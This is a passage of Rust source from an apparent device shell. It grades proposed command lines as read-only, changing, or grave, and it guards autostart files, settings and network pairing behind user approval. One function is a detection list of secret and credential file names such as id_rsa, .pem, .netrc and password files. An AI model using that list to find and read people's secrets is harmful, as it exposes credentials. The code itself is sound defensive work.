//! What a line would do that somebody else has thought of: only look, change something, or something that a person has to say yes to each time. And what would be
//! lost by it, as far as that is known for sure. Whoever proposes a line has no say in this: what isn't on a list here is grave.

use crate::{
    ask::blank,
    parse::Word,
    path,
    syntax::{self, Command, How, List, Piece, Redirect, Test},
    table::{self, Flags},
    work::{Ctx, NULL, idle},
};
use alloc::{boxed::Box, format, rc::Rc, string::String, vec::Vec};
use core::{future::{Future, poll_fn}, pin::pin, task::Poll};
use flyback_home::{Kind, places};
use flyback_systems::System;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Deed {
    Looks,
    /// Nothing is lost by it that Flyback wouldn't ask about.
    Changes,
    Grave,
}

/// Whatever their options and words are.
const LOOKS: &str = " ls pwd cd cat du df tree stat file head grep wc uniq cut paste nl tac rev fold comm cmp diff hex xxd od strings md5sum sha256sum cksum sum zcat free ps uptime uname ver cal date echo printf basename dirname seq expr getconf pathchk true false test [ : help tr expand unexpand iconv from join usb about screen ";
/// These show something if nothing stands behind them.
const ALONE: &str = " zone hostname ip mode port option button disk save open mount columns output cpu geometry shape wifi bluetooth set ";
/// And these show one thing with one word.
const WITH_ONE: &str = " option button geometry shape set ";
const CHANGES: &str = " cp mv mkdir touch zip gzip gunzip unzip mkdisk hdimage sync eject set geometry shape option button mode columns overlay port disk freeze go fast saver clear sound zone menu sleep press ";
/// Settings without which nobody hears him any more.
pub const LINES: [&str; 2] = ["wifi", "bluetooth"];
/// So many words of a line are looked at on the card.
const SOME: usize = 6;
/// What a script may do besides looking, without a person who has read it: in there nobody is asked before something is replaced.
const IN_SCRIPTS: &str = " mkdir touch clear sleep read let shift break continue return exit ";
/// Of these it may have as many as it likes, but not these: they say where something is looked for, or how a line is taken apart.
pub const NOT_ITS_OWN: &str = " PATH IFS HOME PWD OLDPWD OPTIND TMPDIR SHELL ENV USER TERM PPID ";
/// Stands among the names of the person if `$HOME` is another folder.
pub const HOME: &str = "$HOME";
/// What is written there Flyback goes by later: whom it calls, where it gets programs, what was typed and said.
const LISTS: [&str; 9] = [places::DIAL, places::GOPHER, places::GEMINI, places::NEWS, places::NEWS_READ, places::NEWS_DRAFT, places::IRC, places::SOURCES, places::TALK];
/// Of a longer one nobody wants to answer for.
const SCRIPT: u64 = 16 << 10;
/// What these say is made by Flyback, and no stranger's text: names, numbers, settings.
const OURS: &str = " ls pwd cd du df tree stat file free ps uptime uname ver cal date basename dirname seq expr true false test [ : help mkdir touch cp mv rm run set geometry shape mode option button port disk save load eject zone columns screen press sleep menu go ";

/// Their words are names of keys, entries and pages, and no files: in the folder / the page System isn't /system.
const NO_FILES: &str = " press menu sleep ";

/// These read nothing of what is in a file, or only bring it somewhere else as it is, where the guard looks at its name.
const NO_TEXT: &str = " ls pwd cd du df tree stat echo printf basename dirname seq expr true false test [ : mkdir touch rm rmdir cp mv set run menu press sleep eject clear ";
/// So many folders are gone through, and so long, for a key somewhere in them.
const DEEP: usize = 300;
const DEEP_US: u64 = 3_000_000;

/// What they say of a file is its name and numbers, nothing of what is in it: `find` may run them.
const NUMBERS: &str = " wc ls stat file du basename dirname echo ";

fn is_in(list: &str, name: &str) -> bool {
    !name.is_empty() && list.split(' ').any(|n| n == name)
}

/// A command of the line.
struct Simple {
    name: &'static str,
    flags: Flags,
    words: Vec<Word>,
    /// One of its words may come out as an option, or as several words.
    loose: bool,
}

impl Simple {
    fn has(&self, flag: char) -> bool {
        self.flags.iter().any(|f| f.0 == flag)
    }

    /// Without quotes a name has several words, too.
    fn name_of_all(&self) -> String {
        self.words.iter().map(|w| w.text.as_str()).collect::<Vec<_>>().join(" ")
    }

    fn is_rash(&self) -> bool {
        table::find(self.name).is_some_and(|c| self.flags.iter().any(|f| c.is_rash(f.0)))
    }

    fn deed(&self, settings: &[&str]) -> Deed {
        let (name, n) = (self.name, self.words.len());
        let text = |i: usize| self.words.get(i).map_or("", |w| w.text.as_str());
        // -3 is a number.
        let is_plain = self.flags.is_empty() && self.words.iter().all(|w| !w.text.starts_with('-') || w.text[1..].starts_with(|c: char| c.is_ascii_digit()));
        let looks = match name {
            "find" => {
                let is_harmless = |i: usize| match text(i) {
                    "-exec" => is_in(NUMBERS, text(i + 1)),
                    t => !["-exec", "-ok", "-delete", "-fprint", "-fls"].iter().any(|o| t.starts_with(o)),
                };
                // What stands behind these is a pattern, whatever it is.
                let is_pattern = |i: usize| i > 0 && self.words[i].quoted && matches!(text(i - 1), "-name" | "-iname" | "-path");
                // Where it begins may be any one word: if that were -delete, the guard would refuse it.
                let is_start = |i: usize| i == 0 && self.words[i].quoted;
                (0..n).all(|i| is_harmless(i) && (!is_open(&self.words[i]) || is_pattern(i) || is_start(i))) && !self.loose
            }
            "tail" => !self.has('f') && !self.loose,
            "sort" => !self.has('o') && !self.loose,
            "unzip" => self.has('l') && !self.loose,
            "tar" => self.has('t') && !self.has('x') && !self.has('c') && !self.loose,
            "sed" => {
                let extended = self.has('E') || self.has('r');
                self.flags.iter().all(|f| "nErs".contains(f.0)) && self.words.first().is_some_and(|w| is_said(w) && crate::sed::only_speaks(&w.text, extended)) && !self.loose
            }
            "awk" => self.flags.iter().all(|f| "Fv".contains(f.0)) && self.words.first().is_some_and(|w| is_said(w) && crate::awk::parse(&w.text).is_ok_and(|p| p.only_speaks())) && !self.loose,
            "floppy" => n == 0 || n == 1 && matches!(text(0), "info" | "rpm" | "set") && !self.loose,
            "part" => is_plain && (n == 0 || matches!(text(0), "list" | "show" | "check")) && !self.loose,
            "wifi" | "bluetooth" if n == 1 && is_plain && text(0) == "list" => true,
            _ if self.loose && !is_in(LOOKS, name) => false,
            _ => is_in(LOOKS, name) || n == 0 && is_plain && is_in(ALONE, name) || n == 1 && is_plain && is_in(WITH_ONE, name) && !is_open(&self.words[0]) && !path::same(text(0), "reset"),
        };
        if looks {
            return Deed::Looks;
        }
        if !self.is_clear() {
            return Deed::Grave;
        }
        let may = match name {
            "tee" => self.has('a'),
            "sort" => self.has('o'),
            "tar" => !self.has('U'),
            "button" => !path::same(text(0), "reset"),
            // They only make a file, and ask before they replace one.
            "floppy" => matches!(text(0), "read" | "convert"),
            "set" => is_plain && settings.iter().any(|s| path::same(s, text(0))) && !LINES.iter().any(|l| path::same(l, text(0))),
            // A game or a picture. A script or an app does what nobody knows here.
            "run" => is_plain && n > 0 && is_game(&self.name_of_all()),
            _ => is_in(CHANGES, name),
        };
        if may && !self.is_rash() { Deed::Changes } else { Deed::Grave }
    }
}

impl Simple {
    /// Whether all that it changes, and how, stands in the line: no option, destination or name that only the run knows. What is copied or packed may be such a word.
    fn is_clear(&self) -> bool {
        let says = is_said;
        // Of what is brought the names may come later, but the folder is known.
        let brings = |w: &Word| w.quoted || !is_wild(path::parent(&path::whole("/", &w.text)));
        let n = self.words.len();
        let from = match self.name {
            // It gets some value, whichever.
            "set" => return self.words.first().is_some_and(|w| says(w) && !may_be_option(w)),
            "sleep" => return true,
            "cp" | "mv" => 0..n.saturating_sub(1),
            "zip" => 1..n,
            "sort" => 0..n,
            "tar" if self.has('c') => 0..n,
            _ => 0..0,
        };
        let is_clear = |(i, w): (usize, &Word)| if is_in(NO_FILES, self.name) { !is_open(w) } else if from.contains(&i) { brings(w) } else { says(w) || is_in(NEW_NAMES, self.name) && is_begun(w) };
        !self.loose && self.flags.iter().all(|f| !f.1.contains(syntax::UNKNOWN) && !is_wild(&f.1)) && self.words.iter().enumerate().all(is_clear)
    }

    /// Whether what `cp` and `mv` bring gets the name of something there that Flyback starts or keeps.
    fn brings_kept(&self, folder: &str) -> bool {
        let Some((to, from)) = self.words.split_last().filter(|_| matches!(self.name, "cp" | "mv")) else { return false };
        let to = path::whole(folder, &to.text);
        let is_there = |name: &str| is_kept(&path::join(&to, name));
        from.iter().any(|w| {
            let from = path::whole(folder, &w.text);
            let name = path::name(&from);
            match is_open(w) {
                true => STARTS.iter().any(|s| is_there(s)),
                false if !w.quoted && is_wild(name) => STARTS.iter().any(|s| path::fits(name, s) && is_there(s)),
                // The whole home on a stick has them in it.
                false => is_there(name) || crate::errand::leads(&path::join(&to, name)),
            }
        })
    }
}

/// What is looked for where nobody knows the names that come: one of each kind.
const STARTS: [&str; 8] = ["autoexec.sh", "bin", "config.txt", "tryboot.txt", "kernel8.img", "system", "apps", "start4.elf"];

/// Of these the run may find out how a name goes on: what is there already, or starts by itself, the guard sees then.
const NEW_NAMES: &str = " cp mv mkdir touch ";

/// How it begins is known, and that it is no option.
fn is_begun(word: &Word) -> bool {
    is_open(word) && !word.text.starts_with([syntax::UNKNOWN, '-', '~']) && !is_wild(&word.text)
}

/// It comes out as it stands there.
fn is_said(word: &Word) -> bool {
    !is_open(word) && (word.quoted || !is_wild(&word.text))
}

fn is_wild(text: &str) -> bool {
    text.contains(['*', '?', '['])
}

/// Whether an option can come out of it, or several words.
fn may_be_option(word: &Word) -> bool {
    !word.quoted && (is_open(word) || word.text.starts_with(['*', '?', '[']))
}

fn is_game(path: &str) -> bool {
    System::of_path(path).is_some_and(|s| !s.is_text()) && ["/games", "/roms", "/music", "/pictures"].iter().any(|f| path::inside(path, f).is_some_and(|rest| !rest.is_empty()))
}

/// Only the run knows what stands there.
fn is_open(word: &Word) -> bool {
    word.text.contains(syntax::UNKNOWN)
}

#[derive(Default)]
struct Reader<'a> {
    /// Short names and functions of the person: whatever they do.
    own: &'a [String],
    settings: &'a [&'static str],
    folder: &'a str,
    /// Its values are its own, and end with it. At the prompt they would stay.
    is_script: bool,
    all: Vec<Simple>,
    /// The names of its commands, as they were typed.
    typed: Vec<String>,
    /// Files that are written, and whether behind their end.
    to: Vec<(Word, bool)>,
    /// Files that are read behind `<`, and what a loop goes through.
    from: Vec<Word>,
    loops: Vec<Word>,
    /// What `run` is to start, where only a look at the card tells what that is.
    runs: Vec<String>,
    /// Scripts that are to run.
    scripts: Vec<String>,
    /// Settings that get another value.
    sets: Vec<String>,
    worst: Option<Deed>,
}

impl Reader<'_> {
    fn is(&mut self, deed: Deed) {
        self.worst = self.worst.max(Some(deed));
    }

    fn list(&mut self, list: &List) {
        for stage in list.iter().flat_map(|c| core::iter::once(&c.first).chain(c.rest.iter().map(|r| &r.1))).flat_map(|p| &p.stages) {
            stage.redirects.iter().for_each(|r| self.leads(r));
            match &stage.command {
                Command::Simple { assigns, words } => {
                    assigns.iter().for_each(|a| self.word(&a.word));
                    words.iter().for_each(|w| self.word(w));
                    // while IFS= read -r line: only for this one.
                    let is_read = self.is_script && words.first().is_some_and(|w| syntax::said(w).text == "read") && assigns.iter().all(|a| a.name == "IFS");
                    if !is_read && (!assigns.is_empty() && !words.is_empty() || !assigns.iter().all(|a| self.may_be_set(&a.name))) {
                        self.is(Deed::Grave);
                    }
                    self.command(words);
                }
                Command::If { arms, or_else } => arms.iter().flat_map(|a| [&a.0, &a.1]).chain(or_else).for_each(|l| self.list(l)),
                Command::For { name, words, body } => {
                    if !self.may_be_set(name) {
                        self.is(Deed::Grave);
                    }
                    for w in words.iter().flatten() {
                        self.word(w);
                        let said = self.said(w);
                        self.loops.push(said);
                    }
                    self.list(body);
                }
                Command::Count { parts, body } => {
                    parts.iter().for_each(|w| self.word(w));
                    self.list(body);
                }
                Command::While { test, body, .. } => [test, body].into_iter().for_each(|l| self.list(l)),
                Command::Case { word, arms } => {
                    self.word(word);
                    for arm in arms {
                        arm.0.iter().for_each(|w| self.word(w));
                        self.list(&arm.1);
                    }
                }
                Command::Group(body) | Command::Sub(body) => self.list(body),
                // It may have any name, and stays.
                Command::Function(..) => self.is(Deed::Grave),
                Command::Math(word) => self.math(word),
                Command::Test(test) => self.test(test),
            }
        }
    }

    /// Not where programs are looked for, and the like.
    fn may_be_set(&self, name: &str) -> bool {
        !is_in(NOT_ITS_OWN, name)
    }

    /// Whoever calculates with one of these names wants to change it.
    fn math(&mut self, word: &syntax::Word) {
        self.word(word);
        let text = syntax::said(word).text;
        if text.split(|c: char| !c.is_ascii_alphanumeric() && c != '_').any(|n| !self.may_be_set(n)) {
            self.is(Deed::Grave);
        }
    }

    fn said(&self, word: &syntax::Word) -> Word {
        syntax::said_with(word, (!self.own.iter().any(|n| n == HOME)).then_some(path::HOME))
    }

    fn test(&mut self, test: &Test) {
        match test {
            Test::Words(words) => words.iter().for_each(|w| self.word(w)),
            Test::Not(one) => self.test(one),
            Test::Both(_, a, b) => [a, b].into_iter().for_each(|t| self.test(t)),
        }
    }

    /// Commands may stand in the middle of it.
    fn word(&mut self, word: &syntax::Word) {
        for piece in word {
            match piece {
                Piece::Text { .. } => (),
                Piece::Run { list, .. } => self.list(list),
                Piece::Math { word, .. } => self.math(word),
                Piece::Value { name, how: How::Else('=', ..), .. } if !self.may_be_set(name) => self.is(Deed::Grave),
                Piece::Value { how, .. } => match how {
                    How::Plain | How::Length | How::Letters { .. } => (),
                    How::Else(_, _, w) | How::Cut { pattern: w, .. } => self.word(w),
                    How::Swap { pattern, with, .. } => [pattern, with].into_iter().for_each(|w| self.word(w)),
                    How::Part { from, len } => core::iter::once(from).chain(len).for_each(|w| self.word(w)),
                },
            }
        }
    }

    fn leads(&mut self, redirect: &Redirect) {
        match redirect {
            Redirect::Here(w) => self.word(w),
            Redirect::In(w) => {
                self.word(w);
                let w = self.said(w);
                self.from.push(w);
            }
            Redirect::Out(w, behind) | Redirect::Error(w, behind) | Redirect::Both(w, behind) => {
                self.word(w);
                let w = self.said(w);
                if w.text == NULL {
                    return;
                }
                let is_known = !is_open(&w) && !is_kept(&path::whole(self.folder, &w.text));
                self.is(if is_known { Deed::Changes } else { Deed::Grave });
                self.to.push((w, *behind));
            }
            Redirect::On(_, one) => self.leads(one),
            Redirect::NoErrors | Redirect::NoOut | Redirect::ErrorToOut | Redirect::OutToError | Redirect::Same | Redirect::Copy(..) | Redirect::Close(_) => (),
        }
    }

    fn command(&mut self, words: &[syntax::Word]) {
        let mut words: Vec<Word> = words.iter().map(|w| self.said(w)).collect();
        let Some(first) = words.first().cloned() else { return self.is(Deed::Looks) };
        if is_open(&first) || self.own.iter().any(|n| path::same(n, &first.text)) {
            return self.is(Deed::Grave);
        }
        if first.text == "[" || first.text == ":" {
            return self.is(Deed::Looks);
        }
        self.typed.push(first.text.clone());
        if first.text.starts_with(['/', '~', '.']) && first.text != "." {
            let whole = path::whole(self.folder, &first.text);
            return self.is(if words.len() == 1 && is_game(&whole) { Deed::Changes } else { Deed::Grave });
        }
        let Some(known) = table::resolve(&mut words, true) else {
            // volume, volume 40 and volume = 40.
            let is_setting = self.settings.iter().any(|s| path::same(s, &first.text));
            let deed = match words.len() {
                1 if is_setting => Deed::Looks,
                _ if is_setting && !LINES.iter().any(|l| path::same(l, &first.text)) => {
                    self.sets.push(first.text.clone());
                    Deed::Changes
                }
                // What `run` takes, too.
                1 if first.text.starts_with(|c: char| c.is_alphanumeric()) && is_said(&first) => return self.runs.push(first.text),
                _ => Deed::Grave,
            };
            return self.is(deed);
        };
        let Some(one) = simple(known, words.split_off(1)) else { return self.is(Deed::Grave) };
        let mut deed = one.deed(self.settings);
        if self.is_script && is_in(IN_SCRIPTS, one.name) {
            // What read and let set is named in their words.
            let sets = |w: &Word| !is_open(w) && self.may_be_set(w.text.split(|c: char| !c.is_ascii_alphanumeric() && c != '_').next().unwrap_or_default());
            deed = match one.name {
                "read" | "let" if !one.words.iter().all(sets) => Deed::Grave,
                "mkdir" | "touch" if !one.is_clear() => Deed::Grave,
                _ => Deed::Changes,
            };
        }
        if one.name == "printf" && matches!(&one.words[..], [v, name, ..] if v.text == "-v" && (is_open(name) || !self.may_be_set(&name.text))) {
            deed = Deed::Grave;
        }
        // What Flyback starts by itself, or keeps for itself.
        if deed == Deed::Changes && !is_in(NO_FILES, one.name) && one.words.iter().map(|w| &w.text).chain(one.flags.iter().map(|f| &f.1).filter(|f| !f.is_empty())).any(|w| is_kept(&path::whole(self.folder, w))) {
            deed = Deed::Grave;
        }
        if deed == Deed::Changes && one.brings_kept(self.folder) {
            deed = Deed::Grave;
        }
        if deed == Deed::Changes && one.name == "set" {
            self.sets.push(one.words[0].text.clone());
        }
        let is_script = |w: &Word| !is_open(w) && w.text.to_ascii_lowercase().ends_with(".sh");
        if deed == Deed::Grave && matches!(one.name, "run" | "sh" | ".") && one.flags.is_empty() && matches!(&one.words[..], [w] if is_script(w)) {
            self.scripts.push(path::whole(self.folder, &one.words[0].text));
        } else if deed == Deed::Grave && one.name == "run" && one.flags.is_empty() && !one.words.is_empty() && !one.words.iter().any(is_open) {
            self.runs.push(one.name_of_all());
        } else {
            self.is(deed);
        }
        self.all.push(one);
    }
}

fn simple(known: &table::Command, mut words: Vec<Word>) -> Option<Simple> {
    if known.name == "tar" {
        crate::pack::dashed(&mut words);
    }
    // For some of them a name like -delete is an option, wherever it comes from.
    let is_loose = |w: &Word| match known.name {
        "sort" | "tail" | "cp" | "mv" | "zip" | "mkdir" | "touch" if !is_open(w) => false,
        name if is_open(w) => !w.quoted && !(is_in(NEW_NAMES, name) && is_begun(w)),
        // No option has a . in it.
        "find" => may_be_option(w) && (!w.text.contains('.') || w.text.contains('[')),
        _ => may_be_option(w),
    };
    let is_any = words.iter().any(is_loose);
    let is_only_wild = !words.iter().any(|w| !w.quoted && is_open(w));
    let (flags, words) = known.take(words).ok()?;
    let loose = is_any && !(is_only_wild && known.name == "tar" && flags.iter().any(|f| f.0 == 'c'));
    Some(Simple { name: known.name, flags, words, loose })
}

/// What stands there when the line runs, with all values in it: whether that only looks. The command gets the name that it has here.
pub fn looks_now(words: &mut Vec<Word>, settings: &[&str]) -> bool {
    if words.first().is_some_and(|w| matches!(&*w.text, "[" | ":")) {
        return true;
    }
    match table::resolve(words, true) {
        None => matches!(&words[..], [one] if settings.iter().any(|s| path::same(s, &one.text))),
        Some(known) => simple(known, words[1..].iter().map(|w| Word { quoted: w.quoted || w.text.starts_with(['*', '?', '[']), ..w.clone() }).collect()).is_some_and(|one| one.deed(settings) == Deed::Looks),
    }
}

/// What starts by itself, or is Flyback's own.
pub fn is_kept(path: &str) -> bool {
    crate::errand::starts(path) || crate::errand::is_beams(path) || crate::program::seen_from(path).any(|p| path::inside(&p, "/roms").is_some())
}

/// The name by which the shell would start a file, if it doesn't say so itself. `true`: whatever is in it.
pub fn starts_as(path: &str) -> Option<(&str, bool)> {
    let name = path::name(path);
    match name.rsplit_once('.') {
        Some((stem, ending)) => (!matches!(stem, "" | "." | "..") && path::same(ending, "sh")).then_some((stem, true)),
        None => Some((name, false)),
    }
}

/// Whether it is a script or a program by its name.
pub fn is_runnable(path: &str) -> bool {
    path::name(path).rsplit_once('.').is_some_and(|(_, ending)| path::same(ending, "sh") || path::same(ending, "app"))
}

pub fn is_list(path: &str) -> bool {
    crate::program::seen_from(path).any(|p| path::same(&p, crate::history::FILE) || LISTS.iter().any(|l| path::inside(&p, l).is_some()))
}

/// Whether somebody who types this name means something that the shell only looks for behind the files: `dir` is ls as long as there is no dir.sh. Its own commands and the
/// settings go first anyway. A name of a folder or of a group in `help` is typed by whoever wants to see what is in there.
pub fn is_taken(name: &str) -> bool {
    let knows = |others: bool| table::resolve(&mut Vec::from([Word { text: name.into(), quoted: false }]), others).is_some();
    let is_place = places::USERS.iter().any(|u| path::same(path::name(u), name)) || table::TABLE.iter().any(|t| path::same(t.0, name));
    !knows(false) && (knows(true) || is_place || System::of_folder(name).is_some())
}

/// What would come of a file at this path later, though nothing is lost by it now. `behind`: what is there gets more.
pub async fn plants(ctx: &Ctx, path: &str, behind: bool) -> Option<String> {
    let path = ctx.whole(path);
    if is_list(&path) {
        return Some(format!("Flyback goes by what is in {}.", path::shown(&path)));
    }
    if let Ok(Some(found)) = ctx.look(&path).await {
        let is_script = is_runnable(&found.path) || behind && !found.is_folder() && ctx.read(&found.path, 0, 4).await.is_ok_and(|start| runs_by(&start));
        return (behind && is_script).then(|| format!("{} is a script or a program of yours: what comes behind it runs with it.", path::shown(&found.path)));
    }
    let (places, vacant) = { let port = ctx.port.borrow(); (port.places.clone(), port.vacant.clone()) };
    let (name, _) = starts_as(&path).filter(|n| n.1)?;
    let is_at = |p: &str| path::same(p, path::parent(&path));
    // Nobody is used to typing only the first letters of a game in a folder where they seldom are.
    let is_usual = is_at(path::HOME) || places.iter().any(|p| is_at(p));
    if is_taken(name) || crate::commands::is_begun(ctx, name, !is_usual).await {
        return Some(format!("{name} means something else until now. Then it is this script."));
    }
    let is_in_place = places.iter().any(|p| is_at(p) && path::inside(p, places::BIN).is_none());
    if is_in_place || is_vacant(&vacant.borrow(), &path) {
        return Some(format!("{name} may be what you type for something else."));
    }
    None
}

/// The first bytes of a script or a program.
pub fn runs_by(start: &[u8]) -> bool {
    start.starts_with(b"#!") || crate::program::is_tool(start)
}

pub fn is_vacant(vacant: &[String], path: &str) -> bool {
    let path = crate::guard::bare(path);
    vacant.iter().any(|v| path::inside(&path, &crate::guard::bare(v)).is_some())
}

/// Whether what goes there leaves this device. Of a pattern in the first folder nobody knows where it leads.
pub fn leads_out(path: &str) -> bool {
    let first = path.split('/').find(|n| !n.is_empty()).unwrap_or_default();
    path.contains(syntax::UNKNOWN) || is_wild(first) || ["/net", "/usb"].iter().any(|f| path::inside(&places::plain(path), f).is_some())
}

/// Files that a person wouldn't show to anybody. Their names say so, and he hears nothing out of them.
pub fn is_secret(path: &str) -> bool {
    let path = places::plain(path);
    // Half of it is as good.
    let name = path::name(crate::guard::finished(&path)).to_lowercase();
    let (stem, ending) = name.rsplit_once('.').unwrap_or((&name, ""));
    // A copy of what was typed is one, too. A game has lists of tokens, and The Secret of something is one.
    let is_game = System::of_path(&path).is_some_and(|s| !s.is_text());
    let is_plain = stem == "tokens" && matches!(ending, "txt" | "lst" | "csv" | "dat") || matches!(stem, "token-list" | "tokenlist");
    let is_ours = crate::errand::is_beams(&path) || name == path::name(crate::history::FILE) || !is_game && (name.contains("token") && !is_plain || name.contains("secret"));
    is_ours || [".key", ".pem", ".ppk", ".p12", ".pfx", ".kdbx"].iter().any(|e| name.ends_with(e)) || ["id_rsa", "id_ed25519", "id_ecdsa", "id_dsa", ".netrc"].contains(&&*name)
        || ["password", "passwd", "passwort", "credential", "api-key", "apikey", "api_key"].iter().any(|w| name.contains(w))
}

/// Of these a line that does something may read, but what it says then stays here. Flyback's own files otherwise have nothing to hide.
pub fn is_private(path: &str) -> bool {
    is_secret(path) && (!crate::errand::is_beams(&places::plain(path)) || crate::program::seen_from(path).any(|p| path::inside(&p, "/system").is_some()))
}

/// Commands that keep something of Flyback's own, or in which a person goes on by themselves.
pub fn has_own(name: &str) -> bool {
    is_in(" dial ssh wifi bluetooth ask irc news gopher gemini history home mount umount allow hostname ip set format bootdisk grow edit vi mc save load button option pads receive zone ", name)
}

/// What comes of a line where it starts by itself, where Flyback goes by it, or under a name that means something else: whoever says yes has to be told. What the line
/// itself says counts as told. The rest is the answer.
async fn plants_all(ctx: &Ctx, reader: &Reader<'_>, sure: &Rc<crate::guard::Guard>) -> Vec<String> {
    let until = ctx.port.borrow().now + BRINGS_US;
    // Mostly it goes there first.
    let first = reader.all.first().filter(|one| one.name == "cd" && one.words.len() == 1 && !is_open(&one.words[0]));
    let ctx = &Ctx { folder: first.map_or(ctx.folder.clone(), |one| ctx.whole(&one.words[0].text)), ..ctx.clone() };
    let mut said: Vec<&str> = reader.to.iter().map(|t| &*t.0.text).collect();
    let mut all = Vec::new();
    for one in &reader.all {
        let value = |flag| one.flags.iter().rfind(|f| f.0 == flag).map(|f| &*f.1);
        let words = || one.words.iter().map(|w| &*w.text);
        match one.name {
            "tar" if one.has('x') => {
                let names: Vec<&str> = words().collect();
                if let Some(file) = value('f').filter(|_| !one.has('O')) {
                    unpacks(ctx, file, true, value('C').unwrap_or_default(), &names, until, &mut all).await;
                }
            }
            "unzip" if !one.has('l') => {
                let names: Vec<&str> = words().skip(1).collect();
                if let Some(file) = one.words.first() {
                    unpacks(ctx, &file.text, false, value('d').unwrap_or_default(), &names, until, &mut all).await;
                }
            }
            "cp" | "mv" => copies(ctx, one, until, &mut all).await,
            "tar" => said.extend(value('f')),
            "zip" => said.extend(words().next()),
            "mkdir" => words().for_each(|w| sure.tells(&ctx.whole(w), false)),
            // The only one that keeps this list, if it is what the person is asked about.
            "get" if reader.all.len() == 1 => {
                sure.tells(places::SOURCES, false);
                said.extend(words().chain(one.flags.iter().map(|f| &*f.1)));
            }
            "find" | "run" | "sh" | "." | "xargs" | "rm" | "rmdir" => (),
            name if is_in(LOOKS, name) || has_own(name) => (),
            _ => said.extend(words().map(|w| w.strip_prefix("of=").unwrap_or(w)).chain(one.flags.iter().map(|f| &*f.1))),
        }
    }
    said.iter().filter(|w| !w.is_empty() && !w.contains(syntax::UNKNOWN)).for_each(|w| sure.tells(&ctx.whole(w), true));
    let places = ctx.port.borrow().places.clone();
    let mut untold = Vec::new();
    for (i, path) in all.into_iter().enumerate() {
        if i % 32 == 31 {
            idle().await;
        }
        // Most are nothing of that kind, and nobody has to look at the card for them.
        let may = is_kept(&path) || is_list(&path) || is_runnable(&path) || places.iter().any(|p| path::same(p, path::parent(&path)));
        if may && ctx.world({ let (sure, path) = (sure.clone(), path.clone()); move |w| sure.checks(w, &path) }).await.is_err() {
            sure.tells(&path, false);
            untold.push(path);
        }
    }
    untold
}

/// So long an archive is looked through, and folders that are copied.
const BRINGS_US: u64 = 8_000_000;

/// What an archive that is there already brings.
async fn unpacks(ctx: &Ctx, file: &str, is_tar: bool, to: &str, names: &[&str], until: u64, all: &mut Vec<String>) {
    let Ok(Some(found)) = ctx.look(&ctx.whole(file)).await else { return };
    let mut look = pin!(crate::commander::jobs::look_into(ctx, &found, is_tar));
    let some = poll_fn(|cx| if ctx.port.borrow().now >= until { Poll::Ready(None) } else { look.as_mut().poll(cx).map(Some) }).await;
    let to = ctx.whole(to);
    let is_meant = |name: &str| names.is_empty() || names.iter().any(|n| crate::unzip::is_meant(name, n));
    all.extend(some.and_then(Result::ok).unwrap_or_default().iter().filter(|m| is_meant(&m.name)).map(|m| path::join(&to, m.name.trim_end_matches('/'))));
}

/// What is copied or moved, at the path that it gets.
async fn copies(ctx: &Ctx, one: &Simple, until: u64, all: &mut Vec<String>) {
    let Some((to, from)) = one.words.split_last().filter(|(to, _)| !is_open(to)) else { return };
    let whole = ctx.whole(&to.text);
    let is_folder = matches!(ctx.look(&whole).await, Ok(Some(f)) if f.is_folder());
    let mut folders = Vec::new();
    for word in from.iter().filter(|w| !is_open(w)) {
        for f in crate::commands::one(ctx, word).await.unwrap_or_default() {
            let to = if is_folder { path::join(&whole, path::name(&f.path)) } else { whole.clone() };
            if f.is_folder() && (one.name == "mv" || one.has('r') || one.has('R') || one.has('a')) {
                folders.push((f.path, to.clone()));
            }
            all.push(to);
        }
    }
    below(ctx, folders, until, &mut |_, to, _| {
        all.push(to);
        false
    }).await;
}

/// Goes through folders that are here and there, until one is found.
async fn below(ctx: &Ctx, mut folders: Vec<(String, String)>, until: u64, is_it: &mut dyn FnMut(&str, String, bool) -> bool) {
    let mut at = 0;
    while at < folders.len().min(DEEP) && ctx.port.borrow().now < until {
        let (from, to) = folders[at].clone();
        for e in ctx.list(&from).await.unwrap_or_default() {
            let (from, to) = (path::join(&from, &e.name), path::join(&to, &e.name));
            let is_folder = e.kind == Kind::Folder;
            if is_it(&from, to.clone(), is_folder) {
                return;
            }
            if is_folder {
                folders.push((from, to));
            }
        }
        at += 1;
    }
}

/// Whether a line names one of them.
pub fn names_private(line: &str, folder: &str) -> bool {
    line.split(|c: char| c.is_whitespace() || "<>|;&()'\"=".contains(c)).any(|w| !w.is_empty() && is_private(&path::whole(folder, w)))
}

/// By the line alone.
pub fn of(line: &str, folder: &str, own: &[String], settings: &[&'static str]) -> Deed {
    read(line, folder, own, settings, false).filter(|r| r.runs.is_empty() && r.scripts.is_empty()).map_or(Deed::Grave, |r| r.worst.unwrap_or(Deed::Looks))
}

fn read<'a>(line: &str, folder: &'a str, own: &'a [String], settings: &'a [&'static str], is_script: bool) -> Option<Reader<'a>> {
    let mut reader = Reader { own, settings, folder, is_script, ..Reader::default() };
    // An open quote would be closed at the prompt: who knows where.
    syntax::parse(line, false).ok()?;
    reader.list(&syntax::parse(line, true).ok()?);
    Some(reader)
}

pub struct Weighed {
    pub deed: Deed,
    /// What is gone after it.
    pub losses: Vec<String>,
    /// What else is known for sure.
    pub notes: Vec<String>,
    /// Something else has the screen after it.
    pub leaves: bool,
    /// It is `rm` alone, which asks whoever is there.
    pub asks_again: bool,
    /// What looks at the line after a yes.
    pub sure: Rc<crate::guard::Guard>,
}

impl Weighed {
    pub fn says(&self) -> impl Iterator<Item = &String> {
        self.losses.iter().chain(&self.notes)
    }
}

/// Whether it wants the keys of what is in front.
pub fn presses(line: &str) -> bool {
    read(line, "/", &[], &[], false).is_some_and(|r| r.all.iter().any(|one| one.name == "press"))
}

/// Whether it needs the screen or the keys.
pub fn steers(line: &str) -> bool {
    read(line, "/", &[], &[], false).is_some_and(|r| r.all.iter().any(|one| matches!(one.name, "press" | "screen")))
}

/// Who may come in, where things go and who he is: that isn't done on the way to something else. With the words by one of which a person asks for it.
const PEOPLES: [(&str, &str); 5] = [
    ("ssh", "ssh pair koppel kopple schlüssel key scp sftp pc mac computer laptop rechner"),
    ("bluetooth", "bluetooth pair koppel kopple controller gamepad pad tastatur keyboard maus mouse funk wireless"),
    ("wifi", "wifi wi-fi wlan netz netzwerk network internet radio funk"),
    ("allow", "allow erlaub darf permission permit recht"),
    ("ask", "stan setup einrichten model modell schlüssel key adresse address"),
];

/// Whether that is for the person alone, and they haven't asked for it with `words`.
pub fn is_unasked(line: &str, words: &str) -> Option<&'static str> {
    let words = words.to_lowercase();
    // Of a short one all of it: a machine is no Mac.
